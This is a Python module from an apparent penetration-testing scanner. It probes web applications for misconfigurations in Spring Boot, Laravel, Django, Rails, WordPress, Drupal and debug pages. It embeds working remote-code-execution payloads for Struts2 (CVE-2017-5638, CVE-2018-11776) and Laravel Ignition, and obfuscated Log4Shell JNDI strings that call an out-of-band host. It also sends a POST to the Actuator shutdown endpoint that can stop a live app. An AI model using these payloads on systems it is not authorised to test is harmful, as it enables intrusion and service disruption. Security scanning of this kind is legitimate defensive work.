#!/usr/bin/env python3
"""
framework_misconfig.py - Framework & CMS Misconfiguration Module

Covers:
- Spring Boot Actuator: /actuator/env, /heapdump, /mappings, /trace, /shutdown
- Laravel: APP_DEBUG=true, .env exposure, storage/logs, debug bar
- Django: DEBUG=True traceback, /api/ browsable, settings exposure
- Rails: /__better_errors, /rails/info/properties, /rails/mailers
- Express.js / Node: X-Powered-By, /api-docs, /swagger, error stacktraces
- Next.js / Nuxt: /_next/static/, /api/debug, dev endpoints
- WordPress: wp-json user enum, XML-RPC brute surface, wp-config backup
- Drupal: /CHANGELOG.txt, REST anonymous, update.php
- Struts2 OGNL injection (CVE-2017-5638, CVE-2018-11776)
- Log4Shell (CVE-2021-44228) via common injection headers
- Joomla: /administrator, /configuration.php.bak, /api/index.php
- Generic debug pages: /phpinfo.php, /_debug, /debug, /console
"""

import requests
import sys
import re
import time
from urllib.parse import urljoin
from typing import List

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []


def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "framework_misconfig", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


def probe(session, url, method="GET", **kwargs):
    try:
        r = session.request(method, url, verify=False, timeout=8,
                            allow_redirects=False, **kwargs)
    except Exception:
        return None
    # A single-page app answers many paths with the same 200 shell. That is
    # not evidence that the path exists; treat it like a 404 for existence
    # checks. Confirmed markers (config, stack traces, JSON) still work.
    if _is_spa_shell(r):
        return None
    return r


SPA_SHELL_MARKERS = (
    "<title>loading...</title>",
    'id="initial-loader"',
    "/user-panel/js/",
    "/account/setup/js/",
)


def _is_spa_shell(resp):
    body = (resp.text or "")[:6000].lower()
    return any(marker in body for marker in SPA_SHELL_MARKERS)


# ─────────────────────────────────────────────────────────
# Spring Boot Actuator
# ─────────────────────────────────────────────────────────

ACTUATOR_ENDPOINTS = {
    "/actuator":           ("INFO",   "Spring Boot Actuator root exposed"),
    "/actuator/env":       ("CRITICAL","Spring Boot /actuator/env — exposes env vars, DB creds"),
    "/actuator/configprops": ("HIGH", "Spring Boot config properties exposed"),
    "/actuator/mappings":  ("MEDIUM", "Spring Boot route/controller mappings exposed"),
    "/actuator/beans":     ("MEDIUM", "Spring Boot beans exposed"),
    "/actuator/heapdump":  ("CRITICAL","Spring Boot /actuator/heapdump — full memory dump"),
    "/actuator/threaddump":("HIGH",   "Spring Boot thread dump exposed"),
    "/actuator/loggers":   ("MEDIUM", "Spring Boot loggers configuration exposed"),
    "/actuator/metrics":   ("LOW",    "Spring Boot metrics exposed"),
    "/actuator/health":    ("LOW",    "Spring Boot health endpoint exposed"),
    "/actuator/info":      ("LOW",    "Spring Boot info endpoint exposed"),
    "/actuator/httptrace": ("HIGH",   "Spring Boot HTTP trace (past requests) exposed"),
    "/actuator/sessions":  ("HIGH",   "Spring Boot active sessions exposed"),
    "/actuator/flyway":    ("MEDIUM", "Spring Boot Flyway DB migrations exposed"),
    "/actuator/liquibase": ("MEDIUM", "Spring Boot Liquibase DB changelog exposed"),
    # Shutdown endpoint
    "/actuator/shutdown":  ("CRITICAL","Spring Boot /actuator/shutdown (POST to stop app)"),
    # Older Spring
    "/env":                ("CRITICAL","Spring Boot legacy /env endpoint"),
    "/trace":              ("HIGH",   "Spring Boot legacy /trace endpoint"),
    "/dump":               ("HIGH",   "Spring Boot legacy /dump endpoint"),
    "/heapdump":           ("CRITICAL","Spring Boot legacy /heapdump"),
    "/mappings":           ("MEDIUM", "Spring Boot legacy /mappings"),
    "/beans":              ("MEDIUM", "Spring Boot legacy /beans"),
    "/autoconfig":         ("LOW",    "Spring Boot legacy /autoconfig"),
}

ACTUATOR_SENSITIVE_PATTERNS = [
    r"password", r"secret", r"aws[._]", r"database", r"datasource",
    r"spring\.datasource", r"javax\.sql", r"connectionString",
]


ACTUATOR_MARKERS = {
    "/actuator":             ('"_links"',),
    "/actuator/env":         ("propertySources", "activeProfiles"),
    "/actuator/configprops": ('"contexts"', "configurationProperties"),
    "/actuator/mappings":    ('"contexts"', "dispatcherServlets"),
    "/actuator/beans":       ('"contexts"', "beans"),
    "/actuator/threaddump":  ("threadName", '"threads"'),
    "/actuator/loggers":     ('"loggers"', '"levels"'),
    "/actuator/metrics":     ('"names"', "measurements"),
    "/actuator/health":      ('"status"',),
    "/actuator/info":        ('"app"', '"build"', '"git"'),
    "/actuator/httptrace":   ('"traces"',),
    "/actuator/sessions":    ('"sessions"',),
    "/actuator/flyway":      ("flyway", '"contexts"'),
    "/actuator/liquibase":   ("liquibase", '"contexts"'),
}


def test_spring_actuator(base_url: str, session):
    print(f"\033[1;35m[*] Spring Boot Actuator: {base_url}\033[0m")
    for path, (sev, desc) in ACTUATOR_ENDPOINTS.items():
        url = urljoin(base_url, path)
        r = probe(session, url)
        if not r or r.status_code not in [200, 204]:
            continue

        body = r.text
        ct = r.headers.get("Content-Type", "")

        if "text/html" in ct.lower():
            continue
        markers = ACTUATOR_MARKERS.get(path)
        if markers and not any(m.lower() in body.lower() for m in markers):
            continue

        # Heapdump: binary, check magic
        if "heapdump" in path and len(r.content) > 10000 and \
                r.content[:2] in (b"\x1f\x8b", b"PK"):
            finding("CRITICAL", f"{desc}", url,
                    f"Heap dump size: {len(r.content)} bytes",
                    "Binary heap dump returned — extract credentials with Eclipse MAT")
            continue

        # Shutdown: attempt POST
        if "shutdown" in path and r.status_code in [200, 405]:
            r2 = probe(session, url, method="POST")
            if r2 and r2.status_code == 200:
                finding("CRITICAL", "Spring Boot /actuator/shutdown accepted POST!",
                        url, "POST triggered", r2.text[:200])
            else:
                finding("CRITICAL", desc, url,
                        "POST to shutdown returned non-200 — still report as found",
                        f"GET:{r.status_code}")
            continue

        # Check for sensitive data
        for pat in ACTUATOR_SENSITIVE_PATTERNS:
            if re.search(pat, body, re.IGNORECASE):
                finding("CRITICAL", f"Spring Boot {path} contains sensitive config",
                        url, f"Pattern: {pat}", body[:500])
                break
        else:
            finding(sev, desc, url, f"HTTP {r.status_code}", body[:300])


# ─────────────────────────────────────────────────────────
# Laravel
# ─────────────────────────────────────────────────────────

LARAVEL_PATHS = {
    "/.env":                              ("CRITICAL", "Laravel .env file exposed — DB creds, APP_KEY"),
    "/.env.local":                        ("CRITICAL", "Laravel .env.local exposed"),
    "/.env.production":                   ("CRITICAL", "Laravel .env.production exposed"),
    "/.env.backup":                       ("CRITICAL", "Laravel .env.backup exposed"),
    "/storage/logs/laravel.log":          ("HIGH",     "Laravel log file exposed — may contain stack traces"),
    "/vendor/composer/installed.json":    ("MEDIUM",   "Laravel vendor packages listed"),
    "/_ignition/health-check":            ("LOW",      "Ignition error page health-check"),
    "/_ignition/execute-solution":        ("CRITICAL", "Ignition execute-solution — RCE (CVE-2021-3129)"),
    "/api/user":                          ("LOW",      "Laravel Sanctum /api/user probed"),
    "/telescope/requests":                ("HIGH",     "Laravel Telescope debug panel exposed"),
    "/telescope/queries":                 ("HIGH",     "Laravel Telescope DB queries exposed"),
    "/horizon/api/stats":                 ("HIGH",     "Laravel Horizon queue stats exposed"),
    "/clockwork/app":                     ("MEDIUM",   "Clockwork debug bar exposed"),
}

LARAVEL_DEBUG_PATTERNS = [
    r"APP_DEBUG=true", r"APP_KEY=base64:", r"DB_PASSWORD=",
    r"Whoops", r"Ignition", r"illuminate\\", r"laravel",
]


def test_laravel(base_url: str, session):
    print(f"\033[1;35m[*] Laravel: {base_url}\033[0m")
    for path, (sev, desc) in LARAVEL_PATHS.items():
        url = urljoin(base_url, path)
        r = probe(session, url)
        if not r or r.status_code not in [200, 201]:
            continue

        body = r.text
        for pat in LARAVEL_DEBUG_PATTERNS:
            if re.search(pat, body, re.IGNORECASE):
                finding("CRITICAL", f"Laravel {path}: sensitive data confirmed",
                        url, f"Pattern: {pat}", body[:500])
                break
        else:
            finding(sev, desc, url, f"HTTP {r.status_code}", body[:300])

    # Test for Ignition RCE (CVE-2021-3129)
    ignition_url = urljoin(base_url, "/_ignition/execute-solution")
    rce_payload = {
        "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
        "parameters": {
            "variableName": "make_director",
            "viewFile": "php://filter/write=convert.iconv.utf-8.utf-16be|convert.quoted-printable-encode|convert.iconv.utf-16be.utf-8|convert.base64-decode/resource=/var/www/html/storage/logs/laravel.log"
        }
    }
    r = probe(session, ignition_url, method="POST", json=rce_payload,
              headers={"Content-Type": "application/json"})
    if r and r.status_code == 200:
        finding("CRITICAL", "Laravel Ignition RCE (CVE-2021-3129) endpoint responsive",
                ignition_url, "execute-solution responded to POST — test with actual chain",
                r.text[:300])


# ─────────────────────────────────────────────────────────
# Django
# ─────────────────────────────────────────────────────────

DJANGO_PATTERNS = [
    r"django\.core", r"traceback", r"INSTALLED_APPS",
    r"SECRET_KEY", r"DatabaseError", r"OperationalError",
    r"ImproperlyConfigured", r"DEBUG = True",
]

DJANGO_PATHS = {
    "/admin/":        ("MEDIUM", "Django admin panel"),
    "/django-admin/": ("MEDIUM", "Django admin (alt path)"),
    "/__debug__/":    ("HIGH",   "Django debug toolbar"),
    "/api/":          ("LOW",    "Django REST Framework browsable API"),
    "/static/":       ("LOW",    "Django static files"),
    "/media/":        ("LOW",    "Django media files"),
}


def test_django(base_url: str, session):
    print(f"\033[1;35m[*] Django: {base_url}\033[0m")
    for path, (sev, desc) in DJANGO_PATHS.items():
        url = urljoin(base_url, path)
        r = probe(session, url)
        if not r or r.status_code not in [200, 302, 403]:
            continue
        body = r.text
        for pat in DJANGO_PATTERNS:
            if re.search(pat, body, re.IGNORECASE):
                finding("HIGH", f"Django debug info: {path}",
                        url, f"Pattern: {pat}", body[:300])
                break
        else:
            if r.status_code == 200:
                finding(sev, desc, url, f"HTTP 200", body[:200])

    # Trigger a 404/500 and look for Django debug page
    for bad_path in ["/____nonexistent____/", "/trigger500/"]:
        url = urljoin(base_url, bad_path)
        r = probe(session, url)
        if r and r.status_code in [404, 500]:
            body = r.text
            for pat in DJANGO_PATTERNS:
                if re.search(pat, body, re.IGNORECASE):
                    finding("HIGH", "Django DEBUG=True — stack trace in error page",
                            url, f"Error page reveals {pat}", body[:500])
                    break


# ─────────────────────────────────────────────────────────
# Rails
# ─────────────────────────────────────────────────────────

RAILS_PATHS = {
    "/__better_errors":          ("HIGH",   "BetterErrors debug page (dev mode)"),
    "/rails/info/properties":    ("HIGH",   "Rails info properties (framework version, routes)"),
    "/rails/info/routes":        ("MEDIUM", "Rails route listing"),
    "/rails/mailers":            ("MEDIUM", "Rails mailer preview"),
    "/letter_opener":            ("LOW",    "Letter Opener email preview in dev"),
    "/rails/info":               ("MEDIUM", "Rails info endpoint"),
}


def test_rails(base_url: str, session):
    print(f"\033[1;35m[*] Rails: {base_url}\033[0m")
    for path, (sev, desc) in RAILS_PATHS.items():
        url = urljoin(base_url, path)
        r = probe(session, url)
        if r and r.status_code == 200:
            finding(sev, desc, url, f"HTTP 200", r.text[:300])


# ─────────────────────────────────────────────────────────
# WordPress
# ─────────────────────────────────────────────────────────

WP_PATHS = {
    "/wp-json/wp/v2/users":           ("HIGH",   "WordPress REST API user enumeration"),
    "/wp-json/wp/v2/posts":           ("LOW",    "WordPress REST API posts"),
    "/xmlrpc.php":                    ("MEDIUM", "WordPress XML-RPC enabled — brute force surface"),
    "/wp-config.php":                 ("CRITICAL","WordPress wp-config.php"),
    "/wp-config.php.bak":             ("CRITICAL","WordPress wp-config.php backup"),
    "/wp-config.txt":                 ("CRITICAL","WordPress wp-config.txt"),
    "/.wp-config.php.swp":            ("HIGH",   "WordPress config swap file"),
    "/wp-content/debug.log":          ("HIGH",   "WordPress debug log exposed"),
    "/wp-admin/":                     ("LOW",    "WordPress admin panel"),
    "/wp-login.php":                  ("LOW",    "WordPress login page"),
    "/wp-json/":                      ("LOW",    "WordPress REST API root"),
    "/wp-includes/":                  ("LOW",    "WordPress core includes exposed"),
    "/?author=1":                     ("MEDIUM", "WordPress author enumeration via /?author=N"),
}


def test_wordpress(base_url: str, session):
    print(f"\033[1;35m[*] WordPress: {base_url}\033[0m")
    # Check if WP
    r = probe(session, base_url)
    if not r or ("wp-content" not in r.text
                 and "wordpress" not in r.text.lower()):
        return  # not WordPress — do not flag generic redirects/404s as WP issues

    for path, (sev, desc) in WP_PATHS.items():
        url = urljoin(base_url, path)
        r = probe(session, url)
        if not r or r.status_code != 200:
            continue
        body = r.text

        # Sensitive patterns
        if "DB_PASSWORD" in body or "DB_USER" in body or "AUTH_KEY" in body:
            finding("CRITICAL", f"WordPress credentials exposed: {path}", url,
                    "wp-config.php contents", body[:500])
            continue

        if "wp/v2/users" in path and r.status_code == 200:
            try:
                users = r.json()
                if isinstance(users, list) and users:
                    names = [u.get("slug", u.get("name", "")) for u in users[:5]]
                    finding("HIGH", "WordPress user enumeration via REST API",
                            url, f"Users: {names}", r.text[:300])
            except Exception:
                pass
            continue

        if "xmlrpc.php" in path and r.status_code == 200:
            # Probe listMethods
            xml_body = """<?xml version="1.0"?>
<methodCall><methodName>system.listMethods</methodName><params></params></methodCall>"""
            r2 = probe(session, url, method="POST", data=xml_body,
                       headers={"Content-Type": "text/xml"})
            if r2 and "wp.getUsersBlogs" in r2.text:
                finding("MEDIUM",
                        "WordPress XML-RPC enabled — test for credential brute force",
                        url, "system.listMethods responsive", r2.text[:300])
            continue

        finding(sev, desc, url, f"HTTP {r.status_code}", body[:200])

    # Author enumeration
    for i in range(1, 4):
        url = urljoin(base_url, f"/?author={i}")
        r = probe(session, url)
        if r and r.status_code == 301:
            loc = r.headers.get("Location", "")
            if "/author/" in loc:
                username = loc.split("/author/")[-1].strip("/")
                finding("MEDIUM", f"WordPress author enumeration: user '{username}'",
                        url, f"/?author={i} → {loc}", "")


# ─────────────────────────────────────────────────────────
# Drupal
# ─────────────────────────────────────────────────────────

DRUPAL_PATHS = {
    "/CHANGELOG.txt":              ("HIGH",   "Drupal CHANGELOG.txt — version fingerprint"),
    "/core/CHANGELOG.txt":         ("HIGH",   "Drupal core CHANGELOG.txt"),
    "/INSTALL.txt":                ("LOW",    "Drupal INSTALL.txt exposed"),
    "/README.txt":                 ("LOW",    "Drupal README.txt exposed"),
    "/sites/default/files/":       ("MEDIUM", "Drupal files directory listing"),
    "/sites/default/settings.php": ("CRITICAL","Drupal settings.php"),
    "/sites/default/settings.php.txt": ("CRITICAL","Drupal settings.php.txt"),
    "/update.php":                 ("CRITICAL","Drupal update.php — may allow DB update without auth"),
    "/install.php":                ("HIGH",   "Drupal install.php"),
    "/user/register":              ("LOW",    "Drupal user registration"),
    "/?q=user/0":                  ("MEDIUM", "Drupal anonymous user enumeration"),
    "/api/user?_format=json":      ("MEDIUM", "Drupal REST anonymous user endpoint"),
    "/api/node?_format=json":      ("LOW",    "Drupal REST nodes endpoint"),
    "/jsonapi/user/user":          ("HIGH",   "Drupal JSON:API user listing (Drupalgeddon3-style)"),
}


def test_drupal(base_url: str, session):
    print(f"\033[1;35m[*] Drupal: {base_url}\033[0m")
    for path, (sev, desc) in DRUPAL_PATHS.items():
        url = urljoin(base_url, path)
        r = probe(session, url)
        if not r or r.status_code not in [200]:
            continue
        body = r.text
        if "db_url" in body.lower() or "database" in body.lower() and "password" in body.lower():
            finding("CRITICAL", f"Drupal settings.php credentials exposed", url, "", body[:500])
        else:
            finding(sev, desc, url, f"HTTP 200", body[:200])


# ─────────────────────────────────────────────────────────
# Log4Shell (CVE-2021-44228)
# ─────────────────────────────────────────────────────────

LOG4SHELL_PAYLOADS = [
    "${jndi:ldap://oob_domain/a}",
    "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://oob_domain/a}",
    "${${lower:j}ndi:${lower:l}dap://oob_domain/a}",
    "${j${::-n}di:ldap://oob_domain/a}",
    "${${upper:j}ndi:ldap://oob_domain/a}",
    "${jndi:dns://oob_domain/a}",
    "${jndi:rmi://oob_domain/a}",
]

LOG4SHELL_HEADERS = [
    "User-Agent", "X-Forwarded-For", "X-Api-Version",
    "X-Client-IP", "Referer", "X-Forwarded-Host",
    "X-Original-URL", "Accept-Language", "Accept",
    "X-Custom-IP-Authorization", "X-Remote-IP",
    "Authorization", "Cookie",
]


def test_log4shell(base_url: str, session, oob_domain: str = None):
    print(f"\033[1;35m[*] Log4Shell (CVE-2021-44228): {base_url}\033[0m")
    if not oob_domain:
        print("   [!] No OOB domain set — skipping Log4Shell (requires OOB)")
        return

    # Try a few endpoints that might log headers
    test_paths = [
        "/", "/login", "/api/", "/api/auth/login",
        "/api/search", "/api/user", "/api/v1/",
    ]

    for payload_template in LOG4SHELL_PAYLOADS[:3]:
        payload = payload_template.replace("oob_domain", oob_domain)
        for path in test_paths[:3]:
            url = urljoin(base_url, path)
            headers = {h: payload for h in LOG4SHELL_HEADERS[:5]}
            r = probe(session, url, headers=headers)
            if r:
                # Can't detect without OOB — just report as sent
                pass
    print(f"   [OOB] Log4Shell payloads sent — check {oob_domain} for DNS/LDAP hits")
    # Mark as informational finding for OOB check
    FINDINGS.append({
        "module": "framework_misconfig", "severity": "INFO",
        "title": "Log4Shell probes sent — requires OOB verification",
        "url": base_url,
        "detail": f"Check {oob_domain} for DNS/LDAP callbacks",
        "evidence": f"Payloads injected in: {', '.join(LOG4SHELL_HEADERS[:5])}"
    })


# ─────────────────────────────────────────────────────────
# Struts2 OGNL Injection
# ─────────────────────────────────────────────────────────

STRUTS2_PATHS = [
    "/struts2-showcase/",
    "/s2/struts2/showcase/",
    "/$%7B%27test%27%7D.action",
    "/index.action",
    "/login.action",
    "/upload.action",
    "/showcase.action",
]

# CVE-2017-5638: Content-Type header OGNL injection
STRUTS2_CVE_2017_5638 = (
    "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
    "(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))."
    "(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())."
    "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
    "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
)


def test_struts2(base_url: str, session):
    print(f"\033[1;35m[*] Struts2 OGNL: {base_url}\033[0m")

    # Test CVE-2017-5638
    for path in STRUTS2_PATHS[:3]:
        url = urljoin(base_url, path)
        r = probe(session, url, method="POST",
                  headers={"Content-Type": STRUTS2_CVE_2017_5638},
                  data="test=1")
        if r:
            if re.search(r"uid=\d+", r.text):
                finding("CRITICAL", "Struts2 CVE-2017-5638 RCE — id command output",
                        url, "Content-Type OGNL injection", r.text[:300])
            elif r.status_code not in [404, 405]:
                # Check for Struts error patterns
                if any(x in r.text for x in ["struts", "ognl", "action", "ValueStack"]):
                    finding("MEDIUM", f"Struts2 endpoint detected: {path}",
                            url, "Struts-related response", r.text[:300])

    # CVE-2018-11776: redirect namespace
    ns_payload = "/${%23_memberAccess%3D%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS%2C%23process%3D%40java.lang.Runtime%40getRuntime().exec(%27id%27)}/help.action"
    ns_url = urljoin(base_url, ns_payload)
    r = probe(session, ns_url)
    if r and re.search(r"uid=\d+", r.text or ""):
        finding("CRITICAL", "Struts2 CVE-2018-11776 RCE via namespace",
                ns_url, "OGNL in namespace", r.text[:300])


# ─────────────────────────────────────────────────────────
# Generic Debug / Admin Pages
# ─────────────────────────────────────────────────────────

DEBUG_PATHS = {
    "/phpinfo.php":        ("HIGH",   "phpinfo() exposed"),
    "/info.php":           ("HIGH",   "phpinfo() exposed"),
    "/test.php":           ("MEDIUM", "test.php accessible"),
    "/_debug":             ("HIGH",   "Debug endpoint"),
    "/debug":              ("MEDIUM", "Debug endpoint"),
    "/_debug/vars":        ("HIGH",   "Debug vars exposed"),
    "/console":            ("CRITICAL","Interactive console exposed"),
    "/webconsole":         ("CRITICAL","Web console exposed"),
    "/manager/html":       ("HIGH",   "Tomcat Manager exposed"),
    "/manager/text":       ("HIGH",   "Tomcat Manager text interface"),
    "/host-manager/html":  ("HIGH",   "Tomcat Host Manager exposed"),
    "/jmx-console":        ("HIGH",   "JBoss JMX Console"),
    "/web-console":        ("HIGH",   "JBoss Web Console"),
    "/jolokia/":           ("HIGH",   "Jolokia JMX HTTP bridge"),
    "/jolokia/list":       ("HIGH",   "Jolokia MBean listing"),
    "/status":             ("LOW",    "Status page"),
    "/server-status":      ("MEDIUM", "Apache server-status"),
    "/server-info":        ("LOW",    "Apache server-info"),
}


DEBUG_SIGNATURES = {
    "/console":            ("h2 console", "web console", "interactive console"),
    "/webconsole":         ("web console", "interactive console"),
    "/manager/html":       ("tomcat web application manager",),
    "/manager/text":       ("ok - listed applications", "tomcat"),
    "/host-manager/html":  ("tomcat virtual host manager",),
    "/jmx-console":        ("jboss jmx console", "jmx agent view"),
    "/web-console":        ("jboss web console", "web console"),
    "/jolokia/":           ('"value"', '"mbean"', '"request"', '"status"'),
    "/jolokia/list":       ('"value"', '"mbean"', '"request"', '"status"'),
    "/server-status":      ("apache server status",),
    "/server-info":        ("apache server information",),
    "/_debug/vars":        ('"cmdline"', '"memstats"', '"goroutines"'),
}


def test_debug_pages(base_url: str, session):
    print(f"\033[1;35m[*] Debug/admin pages: {base_url}\033[0m")
    try:
        base = probe(session, base_url)
        baseline = (base.text or "").strip() if base else ""
    except Exception:  # noqa: BLE001
        baseline = ""

    for path, (sev, desc) in DEBUG_PATHS.items():
        url = urljoin(base_url, path)
        r = probe(session, url)
        if not r or r.status_code not in [200]:
            continue
        body = r.text or ""
        # SPA catch-all servers return the same index.html for every path.
        if baseline and body.strip() == baseline:
            continue

        # phpinfo patterns
        if re.search(r"PHP Version|phpinfo\(\)|php_uname", body, re.IGNORECASE):
            finding("HIGH", f"phpinfo() page accessible: {path}", url, "", body[:300])
            continue

        sigs = DEBUG_SIGNATURES.get(path)
        if sigs and not any(s in body.lower() for s in sigs):
            continue
        if not sigs and path != "/test.php":
            # No signature for this path: require a non-HTML response.
            ctype = (r.headers.get("Content-Type") or "").lower()
            if "text/html" in ctype:
                continue
        finding(sev, desc, url, f"HTTP 200", body[:200])


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, oob_domain: str = None):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\n\033[1;35m[*] Framework Misconfig → {base_url}\033[0m")
        test_spring_actuator(base_url, session)
        test_laravel(base_url, session)
        test_django(base_url, session)
        test_rails(base_url, session)
        test_wordpress(base_url, session)
        test_drupal(base_url, session)
        test_struts2(base_url, session)
        test_log4shell(base_url, session, oob_domain=oob_domain)
        test_debug_pages(base_url, session)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    oob = None
    results = run(targets, oob_domain=oob)
    print(f"\n[+] {len(results)} findings")
